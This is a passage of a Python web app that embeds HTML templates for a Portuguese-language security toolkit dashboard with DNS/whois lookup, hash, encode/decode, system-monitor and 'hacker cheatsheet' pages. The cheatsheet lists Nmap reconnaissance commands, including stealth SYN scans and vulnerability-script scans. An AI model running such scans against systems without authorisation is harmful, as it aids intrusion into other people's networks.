    function renderReverse(data){const out=document.getElementById('reverse-output');if(data.error){out.innerHTML=`<span style="color:var(--error)">❌ ${data.error}</span>`;return;}let html='<div class="record-block"><div class="record-type">IP → HOSTNAME</div>';if(data.hostnames&&data.hostnames.length>0)data.hostnames.forEach(h=>{html+=`<div class="record-val">→ ${h}</div>`;});else html+='<div class="record-val" style="color:#7c3aed88">Sem PTR record</div>';html+='</div>';if(data.resolved_ips){html+='<div class="record-block"><div class="record-type">DOMÍNIO → IPs</div>';data.resolved_ips.forEach(ip=>{html+=`<div class="record-val">→ ${ip}</div>`;});html+='</div>';}out.innerHTML=html;}
    async function runAll(){const target=document.getElementById('targetInput').value.trim();if(!target){alert('Digite um domínio ou IP');return;}const btn=document.getElementById('btnRun');btn.disabled=true;document.getElementById('dns-output').innerHTML='<span class="loading">⚡ Consultando DNS...</span>';document.getElementById('whois-output').innerHTML='<span class="loading">⚡ Buscando Whois...</span>';document.getElementById('reverse-output').innerHTML='<span class="loading">⚡ Reverse DNS...</span>';try{const[dnsRes,whoisRes,revRes]=await Promise.all([fetch('/api/dns?target='+encodeURIComponent(target)).then(r=>r.json()),fetch('/api/whois?target='+encodeURIComponent(target)).then(r=>r.json()),fetch('/api/rdns?target='+encodeURIComponent(target)).then(r=>r.json())]);renderDns(dnsRes);renderWhois(whoisRes);renderReverse(revRes);}catch(e){['dns','whois','reverse'].forEach(t=>{document.getElementById(t+'-output').innerHTML=`<span style="color:var(--error)">❌ ${e.message}</span>`;});}btn.disabled=false;}
    document.addEventListener('DOMContentLoaded',()=>{document.getElementById('targetInput').addEventListener('keydown',e=>{if(e.key==='Enter')runAll();});});
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# HASH TOOLS
# ------------------------------------------------------------
HASH_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.Hash — Hash Tools</title>
    <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--success:#4ade80;--error:#f87171}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);background-image:radial-gradient(rgba(168,85,247,0.07) 1px,transparent 1px);background-size:40px 40px;color:var(--text);font-family:'Share Tech Mono','Courier New',monospace;min-height:100vh;padding:1rem}
        .container{max-width:780px;margin:0 auto}
        .terminal-bar{display:flex;justify-content:space-between;align-items:baseline;padding:.5rem 0 1rem;border-bottom:1px solid var(--border);margin-bottom:1.5rem;font-size:.85rem;flex-wrap:wrap;gap:.5rem}
        h2{color:var(--accent);font-size:1rem;margin-bottom:1rem;letter-spacing:2px}
        .card{background:var(--card);border:1px solid var(--border);border-radius:16px;padding:1.2rem;margin-bottom:1.2rem}
        textarea,input[type=text]{width:100%;background:transparent;border:1px solid var(--border);color:var(--text);padding:10px 14px;border-radius:12px;font-family:'Share Tech Mono',monospace;font-size:.85rem;outline:none;resize:vertical}
        textarea:focus,input[type=text]:focus{border-color:var(--glow);box-shadow:0 0 8px #a855f740}
        .btn-row{display:flex;gap:.5rem;flex-wrap:wrap;margin:.8rem 0}
        .btn{background:#6b00c820;border:1px solid var(--border);color:var(--text);padding:8px 18px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.8rem;transition:all .2s}
        .btn:hover{background:#6b00c860;box-shadow:0 0 10px var(--glow)}
        .btn.active-algo{border-color:var(--glow);background:#6b00c840;color:#fff}
        .hash-result{background:var(--bg2);border:1px solid #6b00c840;border-radius:10px;padding:.8rem 1rem;margin:.5rem 0;font-size:.78rem;word-break:break-all;display:flex;justify-content:space-between;align-items:center;gap:.5rem;flex-wrap:wrap}
        .hash-label{color:var(--glow);font-size:.7rem;min-width:70px}
        .hash-val{flex:1;word-break:break-all}
        .copy-btn{background:transparent;border:1px solid var(--border);color:var(--accent);padding:3px 10px;border-radius:20px;cursor:pointer;font-size:.7rem}
        .copy-btn:hover{border-color:var(--glow)}
        .verify-result{padding:.6rem 1rem;border-radius:10px;margin-top:.5rem;font-size:.85rem}
        .match{background:#4ade8015;border:1px solid var(--success);color:var(--success)}
        .nomatch{background:#f8717115;border:1px solid var(--error);color:var(--error)}
        .tabs{display:flex;gap:.5rem;flex-wrap:wrap;margin-bottom:1rem}
        .tab{background:transparent;border:1px solid var(--border);color:#7c3aed;padding:6px 16px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.75rem;transition:all .2s}
        .tab.active,.tab:hover{border-color:var(--glow);color:var(--text);background:#6b00c820}
        .back-link{display:inline-block;margin-top:1rem;color:var(--accent);text-decoration:none;font-size:.85rem}
    </style>
</head>
<body>
<div class="container">
    <div class="terminal-bar">
        <div style="color:#a855f7;font-weight:bold">┌─[<span style="color:#c084fc">peek@security</span>:<span style="color:#6b00c8">~</span>]$ <span style="color:#c084fc">./hash --tools</span></div>
        <div style="color:#6b00c880;font-size:.75rem" id="clock"></div>
    </div>
    <div class="card">
        <h2>#️⃣ HASH TOOLS</h2>
        <div class="tabs">
            <button class="tab active" onclick="showSection('gen',this)">Gerar Hash</button>
            <button class="tab" onclick="showSection('verify',this)">Verificar Hash</button>
        </div>
        <!-- GERAR -->
        <div id="section-gen">
            <textarea id="inputText" rows="4" placeholder="Digite o texto para gerar o hash..."></textarea>
            <div class="btn-row">
                <button class="btn active-algo" onclick="selectAlgo('MD5',this)">MD5</button>
                <button class="btn" onclick="selectAlgo('SHA1',this)">SHA-1</button>
                <button class="btn" onclick="selectAlgo('SHA256',this)">SHA-256</button>
                <button class="btn" onclick="selectAlgo('SHA512',this)">SHA-512</button>
                <button class="btn" onclick="selectAlgo('ALL',this)">Todos</button>
            </div>
            <button class="btn" onclick="generateHash()" style="width:100%;margin-bottom:.5rem">⚡ Gerar Hash</button>
            <div id="hashResults"></div>
        </div>
        <!-- VERIFICAR -->
        <div id="section-verify" style="display:none">
            <textarea id="verifyText" rows="3" placeholder="Texto original..."></textarea>
            <div style="margin:.5rem 0"><input type="text" id="verifyHash" placeholder="Hash para comparar..."/></div>
            <div class="btn-row">
                <button class="btn active-algo" id="vAlgoBtn" onclick="selectVerifyAlgo('MD5',this)">MD5</button>
                <button class="btn" onclick="selectVerifyAlgo('SHA1',this)">SHA-1</button>
                <button class="btn" onclick="selectVerifyAlgo('SHA256',this)">SHA-256</button>
                <button class="btn" onclick="selectVerifyAlgo('SHA512',this)">SHA-512</button>
            </div>
            <button class="btn" onclick="verifyHash()" style="width:100%;margin-bottom:.5rem">🔍 Verificar</button>
            <div id="verifyResult"></div>
        </div>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    setInterval(()=>{document.getElementById('clock').innerText=new Date().toLocaleTimeString('pt-BR')},1000);
    let selectedAlgo='MD5';
    let selectedVerifyAlgo='MD5';
    function showSection(name,el){['gen','verify'].forEach(s=>document.getElementById('section-'+s).style.display=s===name?'block':'none');document.querySelectorAll('.tab').forEach(b=>b.classList.remove('active'));el.classList.add('active');}
    function selectAlgo(algo,el){selectedAlgo=algo;document.querySelectorAll('#section-gen .active-algo').forEach(b=>b.classList.remove('active-algo'));el.classList.add('active-algo');}
    function selectVerifyAlgo(algo,el){selectedVerifyAlgo=algo;document.querySelectorAll('#section-verify .active-algo').forEach(b=>b.classList.remove('active-algo'));el.classList.add('active-algo');}
    async function generateHash(){
        const text=document.getElementById('inputText').value;
        if(!text){alert('Digite um texto!');return;}
        const res=await fetch('/api/hash',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({text,algo:selectedAlgo})});
        const data=await res.json();
        if(data.error){document.getElementById('hashResults').innerHTML=`<div style="color:var(--error)">${data.error}</div>`;return;}
        let html='';
        for(const[algo,val] of Object.entries(data.hashes)){
            html+=`<div class="hash-result"><span class="hash-label">${algo}</span><span class="hash-val">${val}</span><button class="copy-btn" onclick="navigator.clipboard.writeText('${val}')">📋</button></div>`;
        }
        document.getElementById('hashResults').innerHTML=html;
    }
    async function verifyHash(){
        const text=document.getElementById('verifyText').value;
        const hashInput=document.getElementById('verifyHash').value.trim();
        if(!text||!hashInput){alert('Preencha todos os campos!');return;}
        const res=await fetch('/api/hash',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({text,algo:selectedVerifyAlgo})});
        const data=await res.json();
        const computed=data.hashes?data.hashes[selectedVerifyAlgo]:'';
        const match=computed.toLowerCase()===hashInput.toLowerCase();
        document.getElementById('verifyResult').innerHTML=`<div class="verify-result ${match?'match':'nomatch'}">${match?'✅ HASH VÁLIDO — arquivo/texto íntegro!':'❌ HASH NÃO CONFERE — conteúdo diferente!'}<br><small>Calculado: ${computed}</small></div>`;
    }
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# ENCODE / DECODE
# ------------------------------------------------------------
ENCODE_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.Encode — Encode/Decode</title>
    <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--success:#4ade80;--error:#f87171}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);background-image:radial-gradient(rgba(168,85,247,0.07) 1px,transparent 1px);background-size:40px 40px;color:var(--text);font-family:'Share Tech Mono','Courier New',monospace;min-height:100vh;padding:1rem}
        .container{max-width:780px;margin:0 auto}
        .terminal-bar{display:flex;justify-content:space-between;padding:.5rem 0 1rem;border-bottom:1px solid var(--border);margin-bottom:1.5rem;font-size:.85rem;flex-wrap:wrap;gap:.5rem}
        h2{color:var(--accent);font-size:1rem;margin-bottom:1rem;letter-spacing:2px}
        .card{background:var(--card);border:1px solid var(--border);border-radius:16px;padding:1.2rem;margin-bottom:1.2rem}
        textarea{width:100%;background:transparent;border:1px solid var(--border);color:var(--text);padding:10px 14px;border-radius:12px;font-family:'Share Tech Mono',monospace;font-size:.85rem;outline:none;resize:vertical}
        textarea:focus{border-color:var(--glow);box-shadow:0 0 8px #a855f740}
        .algo-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(120px,1fr));gap:.5rem;margin:.8rem 0}
        .algo-btn{background:#6b00c815;border:1px solid var(--border);color:#7c3aed;padding:8px 10px;border-radius:10px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.75rem;text-align:center;transition:all .2s}
        .algo-btn:hover,.algo-btn.active{border-color:var(--glow);color:var(--text);background:#6b00c835}
        .action-row{display:flex;gap:.6rem;margin:.8rem 0}
        .btn{background:#6b00c820;border:1px solid var(--border);color:var(--text);padding:10px 22px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.85rem;flex:1;transition:all .2s}
        .btn:hover{background:#6b00c860;box-shadow:0 0 10px var(--glow)}
        .btn.decode{border-color:#4ade8060;color:var(--success)}
        .btn.decode:hover{box-shadow:0 0 10px #4ade8060}
        .result-box{background:var(--bg2);border:1px solid #6b00c840;border-radius:12px;padding:1rem;min-height:50px;font-size:.82rem;word-break:break-all;white-space:pre-wrap;position:relative}
        .copy-fab{position:absolute;top:.5rem;right:.5rem;background:#6b00c820;border:1px solid var(--border);color:var(--accent);padding:3px 10px;border-radius:20px;cursor:pointer;font-size:.7rem}
        .copy-fab:hover{border-color:var(--glow)}
        .back-link{display:inline-block;margin-top:1rem;color:var(--accent);text-decoration:none;font-size:.85rem}
        .label{font-size:.7rem;color:#7c3aed88;margin-bottom:.3rem}
    </style>
</head>
<body>
<div class="container">
    <div class="terminal-bar">
        <div style="color:#a855f7;font-weight:bold">┌─[<span style="color:#c084fc">peek@security</span>:<span style="color:#6b00c8">~</span>]$ <span style="color:#c084fc">./encode --all</span></div>
        <div style="color:#6b00c880;font-size:.75rem" id="clock"></div>
    </div>
    <div class="card">
        <h2>🔄 ENCODE / DECODE</h2>
        <div class="label">ENTRADA</div>
        <textarea id="inputText" rows="4" placeholder="Cole o texto ou dado aqui..."></textarea>
        <div class="label" style="margin-top:.8rem">ALGORITMO</div>
        <div class="algo-grid">
            <div class="algo-btn active" onclick="selectAlgo('base64',this)">Base64</div>
            <div class="algo-btn" onclick="selectAlgo('hex',this)">Hex</div>
            <div class="algo-btn" onclick="selectAlgo('url',this)">URL</div>
            <div class="algo-btn" onclick="selectAlgo('binary',this)">Binário</div>
            <div class="algo-btn" onclick="selectAlgo('rot13',this)">ROT13</div>
            <div class="algo-btn" onclick="selectAlgo('ascii',this)">ASCII</div>
            <div class="algo-btn" onclick="selectAlgo('html',this)">HTML Ent.</div>
            <div class="algo-btn" onclick="selectAlgo('morse',this)">Morse</div>
        </div>
        <div class="action-row">
            <button class="btn" onclick="doEncode()">🔒 Encode</button>
            <button class="btn decode" onclick="doDecode()">🔓 Decode</button>
        </div>
        <div class="label">RESULTADO</div>
        <div class="result-box" id="result">
            <span style="color:#7c3aed88">— resultado aqui —</span>
            <button class="copy-fab" onclick="copyResult()">📋 copiar</button>
        </div>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    setInterval(()=>{document.getElementById('clock').innerText=new Date().toLocaleTimeString('pt-BR')},1000);
    let algo='base64';
    function selectAlgo(a,el){algo=a;document.querySelectorAll('.algo-btn').forEach(b=>b.classList.remove('active'));el.classList.add('active');}
    function setResult(txt){const box=document.getElementById('result');box.innerHTML=`${escHtml(txt)}<button class="copy-fab" onclick="copyResult()">📋 copiar</button>`;}
    function setError(msg){document.getElementById('result').innerHTML=`<span style="color:var(--error)">❌ ${msg}</span><button class="copy-fab" onclick="copyResult()">📋 copiar</button>`;}
    function escHtml(s){return s.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');}
    function copyResult(){const txt=document.getElementById('result').innerText.replace('📋 copiar','').trim();navigator.clipboard.writeText(txt);alert('Copiado!');}
    const MORSE={'A':'.-','B':'-...','C':'-.-.','D':'-..','E':'.','F':'..-.','G':'--.','H':'....','I':'..','J':'.---','K':'-.-','L':'.-..','M':'--','N':'-.','O':'---','P':'.--.','Q':'--.-','R':'.-.','S':'...','T':'-','U':'..-','V':'...-','W':'.--','X':'-..-','Y':'-.--','Z':'--..','0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....','6':'-....','7':'--...','8':'---..','9':'----.'};
    const RMORSE=Object.fromEntries(Object.entries(MORSE).map(([k,v])=>[v,k]));
    function doEncode(){
        const txt=document.getElementById('inputText').value;
        if(!txt){alert('Digite algo!');return;}
        try{
            let r='';
            if(algo==='base64') r=btoa(unescape(encodeURIComponent(txt)));
            else if(algo==='hex') r=Array.from(new TextEncoder().encode(txt)).map(b=>b.toString(16).padStart(2,'0')).join(' ');
            else if(algo==='url') r=encodeURIComponent(txt);
            else if(algo==='binary') r=Array.from(new TextEncoder().encode(txt)).map(b=>b.toString(2).padStart(8,'0')).join(' ');
            else if(algo==='rot13') r=txt.replace(/[a-zA-Z]/g,c=>{const b=c<='Z'?65:97;return String.fromCharCode((c.charCodeAt(0)-b+13)%26+b);});
            else if(algo==='ascii') r=Array.from(txt).map(c=>c.charCodeAt(0)).join(' ');
            else if(algo==='html') r=txt.replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
            else if(algo==='morse') r=txt.toUpperCase().split('').map(c=>c===' '?'/':MORSE[c]||'?').join(' ');
            setResult(r);
        }catch(e){setError(e.message);}
    }
    function doDecode(){
        const txt=document.getElementById('inputText').value.trim();
        if(!txt){alert('Digite algo!');return;}
        try{
            let r='';
            if(algo==='base64') r=decodeURIComponent(escape(atob(txt)));
            else if(algo==='hex') r=new TextDecoder().decode(new Uint8Array(txt.split(/\s+/).map(h=>parseInt(h,16))));
            else if(algo==='url') r=decodeURIComponent(txt);
            else if(algo==='binary') r=new TextDecoder().decode(new Uint8Array(txt.split(/\s+/).map(b=>parseInt(b,2))));
            else if(algo==='rot13') r=txt.replace(/[a-zA-Z]/g,c=>{const b=c<='Z'?65:97;return String.fromCharCode((c.charCodeAt(0)-b+13)%26+b);});
            else if(algo==='ascii') r=txt.split(/\s+/).map(n=>String.fromCharCode(parseInt(n))).join('');
            else if(algo==='html') r=txt.replace(/&amp;/g,'&').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&quot;/g,'"').replace(/&#39;/g,"'");
            else if(algo==='morse') r=txt.split(' / ').map(w=>w.split(' ').map(c=>RMORSE[c]||'?').join('')).join(' ');
            setResult(r);
        }catch(e){setError('Decode falhou: '+e.message);}
    }
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# MONITOR DO SISTEMA
# ------------------------------------------------------------
SYSMON_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.SysMon</title>
    <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--ok:#4ade80;--warn:#fbbf24;--err:#f87171}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);background-image:radial-gradient(rgba(168,85,247,0.07) 1px,transparent 1px);background-size:40px 40px;color:var(--text);font-family:'Share Tech Mono',monospace;min-height:100vh;padding:1rem}
        .topbar{display:flex;justify-content:space-between;align-items:center;padding:.5rem 0 1rem;border-bottom:1px solid var(--border);margin-bottom:1.2rem;font-size:.8rem;flex-wrap:wrap;gap:.4rem}
        .prompt{color:var(--glow)}
        .container{max-width:720px;margin:0 auto}
        .live-row{display:flex;align-items:center;gap:.8rem;margin-bottom:1rem;flex-wrap:wrap}
        .dot{width:7px;height:7px;border-radius:50%;background:var(--ok);box-shadow:0 0 5px var(--ok);animation:blink 1.5s infinite}
        @keyframes blink{0%,100%{opacity:1}50%{opacity:.2}}
        .btn{background:#6b00c815;border:1px solid var(--border);color:var(--text);padding:6px 16px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.75rem}
        .btn:hover{background:#6b00c840;box-shadow:0 0 8px var(--glow)}
        .section{background:var(--card);border:1px solid var(--border);border-radius:12px;padding:1rem;margin-bottom:.8rem}
        .sec-title{font-size:.7rem;color:var(--glow);letter-spacing:2px;margin-bottom:.7rem;display:flex;align-items:center;gap:.4rem}
        .row{display:flex;justify-content:space-between;padding:.3rem 0;border-bottom:1px solid #6b00c812;font-size:.8rem}
        .row:last-child{border-bottom:none}
        .lbl{color:#7c3aed88;font-size:.72rem}
        .val{color:var(--text);text-align:right;max-width:60%;word-break:break-all}
        .bar{background:#6b00c818;border-radius:20px;height:6px;margin:.35rem 0 .15rem;overflow:hidden}
        .bar-fill{height:100%;border-radius:20px;transition:width .5s}
        .pct{font-size:.65rem;color:var(--accent);text-align:right}
        .proc-list{font-size:.75rem;width:100%;border-collapse:collapse}
        .proc-list th{color:var(--glow);font-size:.65rem;letter-spacing:1px;padding:.25rem .4rem;border-bottom:1px solid var(--border);text-align:left}
        .proc-list td{padding:.25rem .4rem;border-bottom:1px solid #6b00c812;color:var(--text)}
        .proc-list tr:hover td{background:#6b00c80a}
        .back{display:inline-block;margin-top:.8rem;color:var(--accent);text-decoration:none;font-size:.8rem}
        .ts{font-size:.65rem;color:#6b00c860}
        .grid2{display:grid;grid-template-columns:repeat(auto-fill,minmax(300px,1fr));gap:.8rem;margin-bottom:.8rem}
    </style>
</head>
<body>
<div class="container">
    <div class="topbar">
        <span class="prompt">┌─[<span style="color:#c084fc">peek@security</span>:<span style="color:#6b00c8">~</span>]$ <span style="color:#c084fc">cat /proc/meminfo</span></span>
        <span style="color:#6b00c880;font-size:.72rem" id="clk"></span>
    </div>
    <div class="live-row">
        <div class="dot"></div>
        <span class="ts">auto‑refresh 5s</span>
        <button class="btn" onclick="load()">↺ agora</button>
        <span class="ts" id="ts"></span>
    </div>

    <div class="grid2">
        <div class="section">
            <div class="sec-title">▸ CPU / SISTEMA</div>
            <div id="cpu"><span style="color:#6b00c860">—</span></div>
        </div>
        <div class="section">
            <div class="sec-title">▸ MEMÓRIA</div>
            <div id="mem"><span style="color:#6b00c860">—</span></div>
        </div>
    </div>

    <div class="grid2">
        <div class="section">
            <div class="sec-title">▸ ARMAZENAMENTO</div>
            <div id="disk"><span style="color:#6b00c860">—</span></div>
        </div>
        <div class="section">
            <div class="sec-title">▸ REDE</div>
            <div id="net"><span style="color:#6b00c860">—</span></div>
        </div>
    </div>

    <div class="section">
        <div class="sec-title">▸ PROCESSOS</div>
        <div id="proc"><span style="color:#6b00c860">—</span></div>
    </div>

    <a href="/" class="back">← dashboard</a>
</div>
<script>
setInterval(()=>{document.getElementById('clk').innerText=new Date().toLocaleTimeString('pt-BR')},1000);

function bar(pct){
    const col = pct>85?'var(--err)':pct>65?'var(--warn)':'var(--glow)';
    return `<div class="bar"><div class="bar-fill" style="width:${pct}%;background:${col}"></div></div><div class="pct">${pct}%</div>`;
}
function row(l,v){return `<div class="row"><span class="lbl">${l}</span><span class="val">${v}</span></div>`;}

async function load(){
    try{
        const d = await fetch('/api/sysmon').then(r=>r.json());
        if(d.error){document.getElementById('cpu').innerHTML=`<span style="color:var(--err)">❌ ${d.error}</span>`;return;}

        // CPU
        const c=d.cpu;
        document.getElementById('cpu').innerHTML =
            row('uso',c.percent+'%') + bar(c.percent) +
            row('núcleos',c.cores) +
            row('freq',c.freq) +
            row('uptime',c.uptime) +
            row('kernel',c.kernel) +
            row('arch',c.arch);

        // MEM
        const m=d.mem;
        document.getElementById('mem').innerHTML =
            row('usada',m.used+' / '+m.total) + bar(m.percent) +
            row('livre',m.free) +
            row('swap',m.swap);

        // DISK
        let dh='';
        d.disks.forEach(k=>{
            dh+=`<div style="margin-bottom:.5rem">
                <div style="font-size:.68rem;color:var(--accent);margin-bottom:.2rem">${k.mount}</div>
                ${row('usado',k.used+' / '+k.total)}${bar(k.pct)}
            </div>`;
        });
        document.getElementById('disk').innerHTML=dh||row('—','N/D');

        // NET
        let nh='';
        d.net.forEach(n=>{
            nh+=`<div style="margin-bottom:.4rem">
                <span style="font-size:.68rem;color:var(--accent)">${n.iface}</span>
                ${row('↑ tx',n.tx)}${row('↓ rx',n.rx)}
            </div>`;
        });
        document.getElementById('net').innerHTML=nh||row('—','N/D');

        // PROC
        if(d.procs&&d.procs.length){
            let t='<table class="proc-list"><tr><th>PID</th><th>NOME</th><th>MEM</th><th>CMD</th></tr>';
            d.procs.forEach(p=>{t+=`<tr><td>${p.pid}</td><td>${p.name}</td><td>${p.mem}</td><td style="color:#7c3aed88;font-size:.68rem">${p.cmd}</td></tr>`;});
            t+='</table>';
            document.getElementById('proc').innerHTML=t;
        }
        document.getElementById('ts').innerText='atualizado '+new Date().toLocaleTimeString('pt-BR');
    }catch(e){
        document.getElementById('cpu').innerHTML=`<span style="color:var(--err)">❌ ${e.message}</span>`;
    }
}
load();
setInterval(load,5000);
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# CHEATSHEET INTERATIVO
# ------------------------------------------------------------
CHEATSHEET_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.Cheatsheet — Referência Hacker</title>
    <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
    <style>
        :root{--bg:#0a0010;--bg2:#0f0018;--card:#110020;--border:#6b00c8;--glow:#a855f7;--text:#d8b4fe;--accent:#c084fc;--success:#4ade80;--warn:#fbbf24;--error:#f87171}
        *{margin:0;padding:0;box-sizing:border-box}
        body{background:var(--bg);background-image:radial-gradient(rgba(168,85,247,0.07) 1px,transparent 1px);background-size:40px 40px;color:var(--text);font-family:'Share Tech Mono','Courier New',monospace;min-height:100vh;padding:1rem}
        .container{max-width:800px;margin:0 auto}
        .terminal-bar{display:flex;justify-content:space-between;padding:.5rem 0 1rem;border-bottom:1px solid var(--border);margin-bottom:1.5rem;font-size:.85rem;flex-wrap:wrap;gap:.5rem}
        h2{color:var(--accent);font-size:1rem;margin-bottom:1rem;letter-spacing:2px}
        .search-row{display:flex;gap:.5rem;margin-bottom:1rem}
        input[type=text]{flex:1;background:transparent;border:1px solid var(--border);color:var(--text);padding:10px 16px;border-radius:40px;font-family:'Share Tech Mono',monospace;font-size:.85rem;outline:none}
        input[type=text]:focus{border-color:var(--glow);box-shadow:0 0 8px #a855f740}
        .cats{display:flex;gap:.4rem;flex-wrap:wrap;margin-bottom:1rem}
        .cat{background:transparent;border:1px solid var(--border);color:#7c3aed;padding:5px 14px;border-radius:40px;cursor:pointer;font-family:'Share Tech Mono',monospace;font-size:.72rem;transition:all .2s}
        .cat.active,.cat:hover{border-color:var(--glow);color:var(--text);background:#6b00c820}
        .section{margin-bottom:1.2rem}
        .section-title{color:var(--glow);font-size:.75rem;letter-spacing:2px;padding:.4rem 0;border-bottom:1px solid #6b00c840;margin-bottom:.6rem}
        .cmd-item{background:var(--bg2);border:1px solid #6b00c825;border-radius:10px;padding:.6rem .8rem;margin-bottom:.4rem;display:flex;justify-content:space-between;align-items:flex-start;gap:.5rem;cursor:pointer;transition:all .2s}
        .cmd-item:hover{border-color:#6b00c880;background:#6b00c810}
        .cmd-code{color:var(--success);font-size:.8rem;flex:1;word-break:break-all}
        .cmd-desc{color:#7c3aed88;font-size:.7rem;margin-top:.2rem}
        .copy-mini{background:transparent;border:1px solid var(--border);color:var(--accent);padding:2px 8px;border-radius:10px;cursor:pointer;font-size:.65rem;white-space:nowrap;flex-shrink:0}
        .copy-mini:hover{border-color:var(--glow)}
        .back-link{display:inline-block;margin-top:1rem;color:var(--accent);text-decoration:none;font-size:.85rem}
        .no-results{color:#7c3aed88;text-align:center;padding:2rem;font-size:.85rem}
    </style>
</head>
<body>
<div class="container">
    <div class="terminal-bar">
        <div style="color:#a855f7;font-weight:bold">┌─[<span style="color:#c084fc">peek@security</span>:<span style="color:#6b00c8">~</span>]$ <span style="color:#c084fc">cat cheatsheet.md</span></div>
        <div style="color:#6b00c880;font-size:.75rem" id="clock"></div>
    </div>
    <h2>📚 CHEATSHEET HACKER</h2>
    <div class="search-row">
        <input type="text" id="searchInput" placeholder="🔍 buscar comando..." oninput="renderAll()">
    </div>
    <div class="cats" id="cats"></div>
    <div id="content"></div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    setInterval(()=>{document.getElementById('clock').innerText=new Date().toLocaleTimeString('pt-BR')},1000);
    const DATA={
        'Linux Básico':[
            {cmd:'ls -la',desc:'Listar arquivos com detalhes'},
            {cmd:'pwd',desc:'Diretório atual'},
            {cmd:'cd /caminho',desc:'Mudar de diretório'},
            {cmd:'mkdir -p dir/sub',desc:'Criar diretório (e subdiretórios)'},
            {cmd:'rm -rf pasta/',desc:'Remover recursivo (cuidado!)'},
            {cmd:'cp -r origem/ destino/',desc:'Copiar recursivo'},
            {cmd:'mv arquivo destino/',desc:'Mover ou renomear'},
            {cmd:'find / -name "*.py" 2>/dev/null',desc:'Buscar arquivos'},
            {cmd:'grep -r "texto" /caminho',desc:'Buscar texto em arquivos'},
            {cmd:'chmod +x script.sh',desc:'Dar permissão de execução'},
            {cmd:'chown user:group arquivo',desc:'Mudar dono do arquivo'},
            {cmd:'cat /etc/os-release',desc:'Versão do sistema'},
            {cmd:'uname -a',desc:'Informações do kernel'},
            {cmd:'df -h',desc:'Espaço em disco'},
            {cmd:'du -sh *',desc:'Tamanho de cada item'},
            {cmd:'free -h',desc:'Memória RAM disponível'},
        ],
        'Termux':[
            {cmd:'pkg update && pkg upgrade',desc:'Atualizar pacotes'},
            {cmd:'pkg install python git nmap',desc:'Instalar pacotes'},
            {cmd:'pkg list-installed',desc:'Pacotes instalados'},
            {cmd:'pip install flask requests',desc:'Instalar libs Python'},
            {cmd:'termux-battery-status',desc:'Status da bateria'},
            {cmd:'termux-wifi-connectioninfo',desc:'Info da rede Wi-Fi'},
            {cmd:'termux-location',desc:'Localização GPS'},
            {cmd:'termux-clipboard-get',desc:'Ler área de transferência'},
            {cmd:'am start -a android.intent.action.VIEW -d URL',desc:'Abrir URL no Android'},
            {cmd:'sshd',desc:'Iniciar servidor SSH no Termux'},
            {cmd:'ssh user@ip -p 8022',desc:'Conectar via SSH no Termux'},
        ],
        'Nmap':[
            {cmd:'nmap -sn 192.168.1.0/24',desc:'Ping scan (host discovery)'},
            {cmd:'nmap -p- target',desc:'Scan todas as portas'},
            {cmd:'nmap -sV target',desc:'Detectar versões de serviços'},
            {cmd:'nmap -O target',desc:'Detectar sistema operacional'},
            {cmd:'nmap -A target',desc:'Scan agressivo (OS+versão+scripts)'},
            {cmd:'nmap -sS target',desc:'SYN scan (silencioso)'},
            {cmd:'nmap --script vuln target',desc:'Checar vulnerabilidades'},
            {cmd:'nmap -p 80,443,22 target',desc:'Portas específicas'},
            {cmd:'nmap -T4 target',desc:'Scan rápido (Aggressive timing)'},
            {cmd:'nmap -oN output.txt target',desc:'Salvar resultado em arquivo'},
        ],
        'Redes':[
            {cmd:'ifconfig / ip addr',desc:'Listar interfaces de rede'},
            {cmd:'ip route',desc:'Tabela de roteamento'},
            {cmd:'netstat -tulpn',desc:'Portas abertas e processos'},
            {cmd:'ss -tulpn',desc:'Alternativa moderna ao netstat'},
            {cmd:'ping -c 4 8.8.8.8',desc:'Teste de conectividade'},
